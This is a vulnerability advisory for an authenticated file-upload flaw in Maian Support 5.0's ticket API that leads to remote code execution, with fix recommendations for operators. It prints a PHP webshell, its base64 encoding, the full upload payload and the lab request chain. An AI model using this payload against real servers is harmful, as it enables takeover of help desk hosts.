# Maian Support 5.0 - API Ticket-Create Unrestricted File Upload Leading to Remote Code Execution

Advisory: https://0day-rubbish.com/blog/api-unrestricted-upload-rce
Repository: https://github.com/Exploit-Garbage/0day-Rubbish
Contact: disclosure@0day-rubbish.com

## 1. Overview

Maian Support is a self-hosted PHP help desk and ticket-tracking application published by Maian Script
World. The research record behind this advisory describes three request surfaces in version 5.0: a
Portal for customers, guarded by a customer session; an Admin surface for staff, guarded by an
administrator session and a CSRF token; and an API for integrations, guarded by a per-installation
apiKey. Each surface has its own authentication and its own upload handling. The API entry is
`/?p=api`, served by `control/system/api.php`. The ticket-creation handler is
`control/system/api/create-tickets.php`, and the attachment write helper is `uploadEmailAttachment()`
in `control/system/api/classes/class.api.php`.

The API is the integration path. An external system presents the apiKey stored in
`help_settings.apiKey` and posts a JSON document describing an operation. `op=ticket` creates a ticket,
including attachments. The attachment object carries a name, an extension and base64-encoded bytes. The
apiKey is generated at installation with the expression recorded in
`install.bak/control/data.php:48`, so it is not a factory default and it is expected to differ per
installation.

This analysis reconstructs that path from the record. Three boundaries are kept explicit. First, the
defect is authenticated: the API requires a valid apiKey. Second, the recorded verification ran against
a local Docker deployment rather than a vendor-operated production instance. Third, only version 5.0 was
analysed. Statements about other versions, other web-server stacks or unauthenticated reachability are
outside the evidence.

The record's three surfaces are worth keeping distinct because the finding turns on a difference between
two of them. The customer Portal and the administrative console are session-based. The API is key-based
and is dispatched through `control/system/api.php`, with `op` selecting the handler. The same ticket
attachment feature exists on the web UI with an extension allow-list, while the API path is recorded as
not applying that allow-list. That difference is the subject of this analysis.

## 2. Vulnerability Summary

The finding is CWE-434, unrestricted upload of a file with a dangerous type, reaching remote code
execution. The API ticket-creation path accepts an attachment whose filename is supplied by the caller
and writes its decoded bytes into a directory beneath the web root. The recorded extraction at
`control/system/api/create-tickets.php:157` uses `$attachments['name']` and does not call `type()`, and
the recorded write path does not apply `mswCleanFile()`. The write helper composes the destination from
the attachment root, a year component, a month component and the supplied filename, then calls `mswFPC()`
with the base64-decoded data. Because the filename is not constrained, a caller can choose `shell.php`.
The file lands in `content/attachments/<year>/<month>/`, a directory the record describes as
world-writable and without an `.htaccess`. The recorded Apache configuration applies `<FilesMatch \.php$>`
to all directories, so a request to the landed file passes it to the PHP interpreter. The record
demonstrates a one-line webshell that calls `system($_GET['c'])` and returns command output.

The same feature has an extension allow-list on the web UI side. The record points to
`class.tickets.php:78` and the `type()` call; `.php` is rejected there. The API path does not call
`type()`. This is the core inconsistency: the same product feature, ticket attachment upload, validates
the extension on one entry point and not on the other. The record calls the API path a complete bypass of
the web UI's white-list.

The recorded conditions for the chain are:

- A valid apiKey stored in `help_settings.apiKey`.
- An API request with `op=ticket` and an attachment object.
- An attachment root writable by the web-server user; the record describes `content/attachments/` as
  `drwxrwxrwx`.
- The attachments directory serving HTTP requests and carrying no execution-denying `.htaccess`.
- Apache configured with `<FilesMatch \.php$>` so that a `.php` file in that directory is executed.

All five conditions are recorded. No additional precondition is invented here. This is not a
default-credential finding: the apiKey is not a default value. It is not an unauthenticated finding: the
record's review of unauthorised candidates did not reach the key. It is not a memory-corruption finding:
the primitive is a file write. It is not a claim about any version other than 5.0.

## 3. Authentication Boundary

Authentication class: authenticated. The API requires the integrator apiKey stored in
`help_settings.apiKey`. The key is generated at installation; the record gives the generation expression
at `install.bak/control/data.php:48`:

```php
// install.bak/control/data.php:48
$apiKey = strtoupper(substr(md5(uniqid(rand(), 1)), 3, 10) . '-' . substr(md5(uniqid(rand(), 1)), 3, 8));
```

The record characterises the check at `control/system/api.php:40` as a loose equality comparison against
the stored key. It does not present a bypass of that check. Its reachability review instead enumerates
the candidate unauthorised routes it examined and reports that none yields the key: a voting SQL
injection is neutralised by `htmlspecialchars`; a `$_POST` SQL injection is escaped by `mswSQL`; the
installer PRNG is assessed at roughly 2^84 of entropy; and the logs directory is denied by `.htaccess`
with a 403 response. On that basis the record classifies the issue as authenticated, apiKey-gated remote
code execution, and states that an apiKey leak path would be the condition that changes the
classification. This advisory does not assume such a leak and publishes the authenticated reading only.

The apiKey is expected authentication for an integration client. It is not a default value, it is not
shipped in an unauthorised HTTP response according to the record, and it is not shared across
installations. A caller holding the key is authenticated to the ticket API, not to the administrative
console. That distinction is why the privileges-required metric is Low rather than None or High. The
attacker needs a valid credential, so an unauthenticated reading is unsupported. The credential is not an
administrator session and does not carry administrative authority, so an administrator-only reading is
also unsupported. The record places the key at the expected authentication boundary of the API and
identifies the defect as what that API allows an authenticated caller to write.

No claim is made that the apiKey can be obtained, guessed or bypassed without authorization. No claim is
made about the security of the Portal login, the Admin login, the installer PRNG beyond the record's
assessment, or any other authentication component. The authenticated reading is the only reading this
package publishes; the rejected CVSS readings are printed in the summary for transparency and are not
used.

## 4. Attack Surface

The network endpoint is `/?p=api` on the Maian Support web root. The recorded request method is POST and
the recorded content type is `application/x-www-form-urlencoded`, carrying a URL-encoded JSON document.
The API is a separate surface from the administrative console; the recorded exploit supplies the apiKey
and does not use an administrator session or a CSRF token. The handler `control/system/api.php` reads
`php://input` at `control/system/api.php:33`, URL-decodes it and JSON-decodes it. The operation selected
by `op=ticket` is dispatched at `control/system/api.php:48`.

The ticket object fields used by the recorded exploit are `name`, `email`, `dept`, `subject`, `comments`,
`priority`, and `attachments.file.name`, `attachments.file.ext`, `attachments.file.data`. The record
documents two of the field values as valid: `dept` = 1 (General Support) and `priority` = `low` (id 1).
The request reaches the ticket handler with a valid apiKey and those fields; no other request is needed
to reach the write.

The write surface is `content/attachments/` beneath the application web root, with year/month
subdirectories. The record's landed path uses numeric year and month components. The directory is
recorded as `drwxrwxrwx`; the record states that it has no `.htaccess`; and the Apache configuration's
`<FilesMatch \.php$>` applies to all directories. The application web root recorded in the container is
`/var/www/maian/public`. The write is therefore reachable by HTTP GET and is executed by the interpreter
for a `.php` name.

The Portal and Admin surfaces exist for other operations. This finding is specific to the API path. The
record notes that the web UI ticket upload has `type()` at `class.tickets.php:78`, and that the API path
bypasses it. The record does not report an exploit of other API operations or of other upload handlers,
and this analysis does not claim one. The attack surface considered here is the API ticket-creation
attachment field plus the web-served attachment directory it writes into.

## 5. Sink Identification

The sink is `uploadEmailAttachment($file, $attachment, $rn)` in
`control/system/api/classes/class.api.php`. The recorded path construction and write are:

```php
// class.api.php uploadEmailAttachment($file, $attachment, $rn)
$U = attachpath.'/'.$Y.'/'.$M.'/'.$file;
mswFPC($U, base64_decode($attachment));
```

The `$file` argument reaches this call from the JSON field
`tickets.ticket.attachments.file.name` through `create-tickets.php:157`. There is no extension check at
this call. There is no `mswCleanFile()` transform on the API path. The record's contrast is the web UI
path, which calls `type()` at `class.tickets.php:78`, where the hard allow-list rejects `.php`. The
filename is therefore both attacker-controlled and used as written.

The record's code comment names `date('Y')` and `date('M')` for the year and month components, while the
landed path in the result record uses numeric year and month components
(`content/attachments/<year>/<month>/shell.php`). This package reproduces the recorded evidence: the
shipped PoC probes numeric year/month pairs from the local clock and writes a unique PHP filename. It
does not depend on the exact date expression beyond that probe.

The record does not test path traversal sequences, and this advisory does not claim one. The demonstrated
primitive is an arbitrary filename within the attachment year/month directory, including a `.php`
extension. The sink is reached after authentication and after the ticket-creation operation has parsed
the attachment object.

## 6. Source Identification

The source is the API request body. `control/system/api.php:33` reads the raw request body and URL-decodes
it:

```php
// control/system/api.php:33
$data = urldecode(file_get_contents('php://input'));
```

The decoded text is a JSON document. The recorded shape is:

```json
{"api":"<apiKey>","op":"ticket","tickets":{"ticket":{"name":"Integration User","email":"integration@example.com","dept":"1","subject":"Support request","comments":"Please review the attached diagnostic file.","priority":"low","attachments":{"file":{"name":"shell.php","ext":"php","data":"PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pgo="}}}}}
```

The source of the filename is `tickets.ticket.attachments.file.name`. The source of the bytes is
`tickets.ticket.attachments.file.data`, base64-encoded. The `ext` member is also present in the recorded
payload; the extraction that reaches the sink is recorded as `$fnme = $attachments['name']` at
`create-tickets.php:157`. The name passes through `strtr($fnme, ' ', '+')` at
`create-tickets.php:158` before it reaches the write helper.

The leading `urldecode()` matters for construction: a raw `+` in the JSON body becomes a space. Base64 can
contain `+`, `/` and `=`, so the recorded exploit URL-encodes the whole JSON document. The `strtr` at
`create-tickets.php:158` maps spaces back to plus signs in the extracted filename; the recorded exploit
does not rely on that repair for the attachment bytes, because it encodes the whole body before sending.
The `api` member carries the apiKey, which is checked at `control/system/api.php:40`; the `op` member
selects the ticket handler at `control/system/api.php:48`.

## 7. Data Flow

The full flow recorded in the research is:

```
POST /?p=api (URL-encoded JSON body)
  -> control/system/api.php:33   $data = urldecode(file_get_contents('php://input'))
  -> control/system/api.php:40   loose key check against help_settings.apiKey
  -> control/system/api.php:48   op=ticket dispatches to class.api.php ticket()
  -> control/system/api/create-tickets.php:157   $fnme = $attachments['name']
  -> control/system/api/create-tickets.php:158   strtr($fnme, ' ', '+')
  -> control/system/api/classes/class.api.php   uploadEmailAttachment($fnme, $attachment, $rn)
  -> $U = attachpath.'/'.$Y.'/'.$M.'/'.$fnme
  -> mswFPC($U, base64_decode($attachment))
  -> content/attachments/<year>/<month>/shell.php
GET /content/attachments/<year>/<month>/shell.php?c=id
  -> Apache executes the PHP file
  -> system($_GET['c'])
  -> uid=33(www-data)
```

The server response to the POST is HTTP 200 with
`{"status":"OK","ticketID":"...","message":"Ticket has been created..."}`. The GET returns HTTP 200 with
command output. The record's first command was `id`; the output was
`uid=33(www-data) gid=33(www-data) groups=33(www-data)`.

The data path is short and has no transformation that could neutralise the filename. The URL decode
happens before JSON parsing; the JSON parser returns the name; the ticket handler extracts the name and
applies the space-to-plus `strtr`; the write helper builds the path and writes the decoded bytes. The
extension is carried entirely by the attacker-supplied name. The directory components come from the
server clock, so the exploit has to discover the resulting year/month pair; the record's exploit does
this by probing a short list of recent months. This is why the trigger step is a small search rather than
a single fixed URL.

## 8. Exploit Construction

The recorded webshell is:

```php
<?php system($_GET['c']); ?>
```

Its base64 form, with the trailing newline used in the record, is:

```
PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pgo=
```

The recorded API payload is the JSON document from section 6 with `name` set to `shell.php`, `ext` set to
`php`, and `data` set to the base64 value. The record documents two field values as valid: `dept` = 1
(General Support) and `priority` = `low` (id 1). The exploit URL-encodes the complete JSON document with
`urllib.parse.quote(body, safe='')` so that the base64 `+`, `/` and `=` survive the server's leading
`urldecode()`.

After the POST succeeds, the exploit issues:

```
GET /content/attachments/<year>/<month>/shell.php?c=id
```

and repeats the GET for a few candidate year/month directories because the write helper derives them
from the server clock. The recorded `id` command returned the `www-data` identity; `uname` returned a
Linux kernel string. The recorded marker test wrote a value through the same `c` parameter into a file
under `/tmp` and read it back with `docker exec`, confirming that the output was produced by arbitrary
command execution rather than by a fixed response.

The exploit is a direct use of the write primitive. It does not need a second request to create a file,
a parser trick or a race. Authentication is the only gate, and the integration key is the expected input
to that gate. The exploit cannot be reduced to a default-credential attack because the record states that
the apiKey is generated at installation and is not a default value. It also cannot be described as
unauthenticated because the record's review of unauthorised candidates did not obtain the key.

## 9. Dynamic Verification

The recorded execution environment is a Docker deployment: `maian-web` on
`php:8.2-apache-bookworm` and `maian-db` on `mysql:8.0`, with the target reached at `127.0.0.1:8089`
and the product version 5.0. The researcher held the apiKey. The requests were addressed to loopback
inside the verification host; the target was not a vendor-operated production instance, and the request
path did not traverse the internet. The run was recorded as a Docker-lab verification, not a field
deployment.

The recorded POST and GET are:

```http
POST /?p=api HTTP/1.1
Content-Type: application/x-www-form-urlencoded
<URL-encoded JSON payload>

HTTP/1.1 200 OK
{"status":"OK","ticketID":"...","message":"Ticket has been created..."}
```

```http
GET /content/attachments/<year>/<month>/shell.php?c=id HTTP/1.1

HTTP/1.1 200 OK
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The record adds three pieces of evidence beyond the two HTTP transactions:

- A marker written through the same `c` parameter into a file under `/tmp`, then read back inside the
  container with `docker exec`. The read-back value matched the written value.
- A `uname` invocation returned a Linux kernel string:
  `Linux 91a93401ef24 5.10.134-19.2.al8.x86_64 #1 SMP ... x86_64 GNU/Linux`.
- A container-side listing confirmed the PHP file under
  `/var/www/maian/public/content/attachments/<year>/<month>/shell.php`, owned by `www-data`.

The recorded result is arbitrary command execution as `www-data`, not a fixed response and not a
single-purpose file write. The marker round-trip and the `uname` output both show that the uploaded PHP
is executing commands on the host. The `id` output shows the execution identity. The container-side
listing shows the file on disk. No privilege beyond `www-data` is shown; the record does not test
privilege escalation beyond that identity, and this advisory does not claim one.

Verification boundary: the source record is a container-lab verification with one Docker deployment, one
researcher-held apiKey, one uploaded webshell and the recorded commands. It does not establish an
unauthenticated path, a production deployment, other versions, other web-server stacks or a vendor fix.
The package PoC is an adaptation, not a new validation: it uploads a marker-only PHP file, defaults
`--target` to 192.0.2.10, accepts `--port` and `--api-key`, verifies the marker echo and the marker file,
and performs no destructive action. It writes no file other than the marker and the marker-only PHP
probe, and it runs no command through a shell.

## 10. Reachability and Security Impact

Reachability is authenticated. The API key is required, and the record's candidate unauthorised paths
are enumerated in section 3; none yields the key. The finding is therefore not an unauthenticated
vulnerability. The key is not a default value. A holder of the key is an integration client, not an
administrator. The vulnerability is what the API does with an authenticated request: it writes an
attacker-named file into a web-executable directory.

The CVSS reading is `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High. The metric explanations
and the rejected readings are printed in the summary. In brief, the network vector reflects the HTTP
endpoint; the low complexity reflects the two-request chain; the low privileges reflect the required but
non-administrative apiKey; there is no user interaction; scope is unchanged because the code runs within
the same application authority; and all three impact metrics are High because command execution
compromises the application's files, data and availability.

Security impact: remote code execution as the web-server user. The recorded execution returned
`uid=33(www-data) gid=33(www-data) groups=33(www-data)`. The attacker gains the ability to run arbitrary
commands at that identity, including reading and writing the application tree under the web root and
whatever else the web-server user can reach. As with any command execution at that identity, secrets the
application can load are exposed and the application's own data can be read or altered; the record does
not enumerate those secrets and this advisory does not claim a specific secondary secret. The attacker
can persist at the web identity for as long as the uploaded file remains, and the file write itself is
enough to place further code in the application tree.

The actor is any holder of the apiKey. That is a low-privileged integration credential, but the
consequence is server-side code execution, which is a clear privilege transition inside the application.
The record does not name a CVE identifier; no identifier assigned. The record does not present an
unauthenticated route, and this advisory does not claim one. The record also does not test lateral
movement to other hosts, privilege escalation beyond `www-data`, or persistence across reinstatement; none
of those is claimed. The verification's non-destructive marker and `id`/`uname` commands bound the
demonstrated effect to code execution and file placement in the lab.

## 11. Fix Recommendations

1. Route the API attachment through the same validator as the web UI. At the point
   `create-tickets.php:157` extracts `$fnme`, call `type()` before `uploadEmailAttachment()`. The
   recorded web UI calls `type()` at `class.tickets.php:78` and its allow-list rejects `.php`; the API
   path should reach the same decision.
2. Apply `mswCleanFile()` to the name as defence in depth. The record describes at least a `.php` to
   `.phps` conversion. This is a secondary control, not a substitute for the allow-list.
3. Stop using the client filename for the landed name. Generate a server-side name and derive the
   extension from a validated type rather than from `attachments.file.name`. Treat the original name as
   metadata only.
4. Move uploaded attachments outside the web root, or serve them only through an application download
   endpoint that applies a non-executable content type and a `Content-Disposition` header.
5. Deny execution in `content/attachments/`. Add an `.htaccess` with `php_flag engine off` or
   `Require all denied`, and provide the documented equivalent for other web servers. Re-check that the
   directory does not become executable again.
6. Unify upload validation across the Portal, Admin and API entry points behind one shared validator.
   The finding is an inconsistency between two entry points; a shared validator prevents the surfaces
   from drifting apart.
7. Restrict the attachment capability on the API where integrations do not need it. Minimise the holders
   of `help_settings.apiKey` and rotate the key after any suspected exposure. The key is a low-privilege
   credential, but its compromise is a path to server code execution.
8. Add a regression test that submits a `.php` attachment through the API ticket path and asserts that it
   is rejected or neutralised. Repeat it for the other dangerous extensions the web UI allow-list
   excludes, and test the API path separately from the web UI path.
9. Monitor for files appearing under `content/attachments/` with executable extensions and for API
   ticket-creation requests that carry attachment names with server-side extensions.
10. Apply the vendor's fixed release when one is available. The record does not document a vendor fix,
    so this advisory does not claim that one exists; operators should track the vendor's
    release channel and use the code-level controls above until a fix is verified.

## 12. CWE

CWE-434: Unrestricted Upload of File with Dangerous Type. The product accepts a caller-supplied filename
on the API ticket attachment path and writes the decoded bytes into a web-executable directory without the
`type()` allow-list or the `mswCleanFile()` protection recorded on the web UI path. The filename carries
the extension, the destination is served by Apache, and the recorded `<FilesMatch \.php$>` configuration
executes a `.php` file. That is the unrestricted upload of a dangerous type, and it is the primary and
only CWE assigned in this package. The record names CWE-434.

The CWE mapping is supported by the direct comparison in the record: the web UI path uses `type()` at
`class.tickets.php:78` and the API path does not. The record does not propose a separate CWE for the
authentication layer, and none is added here. There is no memory-corruption component, no default
credential and no unauthenticated route claimed.

No CVE identifier is named in the source record; no identifier assigned. The CVSS score is
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High. The verification and the privileges-required
rationale are stated in the sections above and in the summary.
